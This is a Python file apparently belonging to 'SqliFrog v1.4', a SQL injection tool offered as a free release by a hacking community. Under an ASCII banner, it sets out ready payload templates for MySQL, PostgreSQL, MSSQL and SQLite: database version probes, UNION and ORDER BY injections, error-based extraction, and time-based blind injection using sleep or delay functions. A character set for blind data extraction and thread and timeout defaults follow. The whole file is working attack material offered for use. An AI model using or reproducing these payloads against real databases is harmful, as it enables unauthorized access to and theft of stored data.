#develope by frog
BANNER = r"""
   _____            _ _____                     
  / ____|          (_)  __ \                    
 | (___   __ _ _ __ _| |__) | __ ___   __ _     
  \___ \ / _` | '__| |  ___/ '__/ _ \ / _` |    
  ____) | (_| | |  | | |   | | | (_) | (_| |    
 |_____/ \__, |_|  |_|_|   |_|  \___/ \__, |    
          __/ |                        __/ |    
         |___/                        |___/     
        SqliFrog v1.4 — MRFROG
   Myanmar Hack Community — Free Release
"""

DBMS_PAYLOADS = {
    "MySQL": {
        "version": "' AND @@version IS NOT NULL-- -",
        "concat": "concat(0x3a,",
        "sleep": "SLEEP({})",
        "if": "IF({},SLEEP({}),0)",
        "substr": "SUBSTRING(({}),{},1)",
        "ascii": "ASCII(SUBSTRING(({}),{},1))",
        "order": "' ORDER BY {}-- -",
        "union": "-1' UNION SELECT {}-- -",
        "error": "' AND extractvalue(1,concat(0x7e,({})))-- -",
        "comment": "-- -",
    },
    "PostgreSQL": {
        "version": "' AND version() LIKE '%PostgreSQL%'-- -",
        "concat": "concat(",
        "sleep": "pg_sleep({})",
        "if": "CASE WHEN {} THEN pg_sleep({}) ELSE pg_sleep(0) END",
        "substr": "SUBSTRING(({}) FROM {} FOR 1)",
        "ascii": "ASCII(SUBSTRING(({}) FROM {} FOR 1))",
        "order": "' ORDER BY {}-- -",
        "union": "-1' UNION SELECT {}-- -",
        "error": "' AND 1=CAST(({}) AS INT)-- -",
        "comment": "-- -",
    },
    "MSSQL": {
        "version": "' AND @@version LIKE '%Microsoft%'-- -",
        "concat": "CONCAT(",
        "sleep": "WAITFOR DELAY '0:0:{}'",
        "if": "IF {} WAITFOR DELAY '0:0:{}'",
        "substr": "SUBSTRING(({}),{},1)",
        "ascii": "ASCII(SUBSTRING(({}),{},1))",
        "order": "' ORDER BY {}-- -",
        "union": "-1' UNION SELECT {}-- -",
        "error": "' AND 1=CONVERT(int,({}))-- -",
        "comment": "-- -",
    },
    "SQLite": {
        "version": "' AND sqlite_version() LIKE '%'-- -",
        "concat": "||",
        "sleep": "randomblob(100000000)",
        "if": "CASE WHEN {} THEN randomblob(100000000) ELSE 0 END",
        "substr": "SUBSTR(({}),{},1)",
        "ascii": "UNICODE(SUBSTR(({}),{},1))",
        "order": "' ORDER BY {}-- -",
        "union": "-1' UNION SELECT {}-- -",
        "error": "' AND 1=CAST(({}) AS INT)-- -",
        "comment": "-- -",
    },
}

CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+{}[]:;,.?/\\| "
DEFAULT_THREADS = 10
DEFAULT_TIMEOUT = 15
DEFAULT_DELAY = 0.0
DEFAULT_MAX_COLS = 20
UNICODE_RANGE = (0, 0x10FFFF)
